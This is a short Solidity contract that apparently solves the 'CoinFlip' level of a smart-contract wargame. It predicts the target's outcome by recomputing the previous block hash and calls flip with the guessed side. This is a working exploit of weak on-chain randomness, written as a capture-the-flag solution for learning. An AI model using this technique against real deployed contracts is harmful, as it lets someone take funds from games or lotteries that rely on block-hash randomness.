//SPDX-License-Identifier:MIT
pragma solidity ^0.8.0;

import "./Level03_CoinFlip.sol";

contract CoinFlipAttacker {
    CoinFlip public target;
    uint256 FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968;

    constructor(address _target) {
        target = CoinFlip(_target);
    }

    function attack() public {
        {
            uint256 blockValue = uint256(blockhash(block.number - 1));
            uint256 coinFlip = blockValue / FACTOR;
            bool side = coinFlip == 1 ? true : false;
            target.flip(side);
        }
    }
}
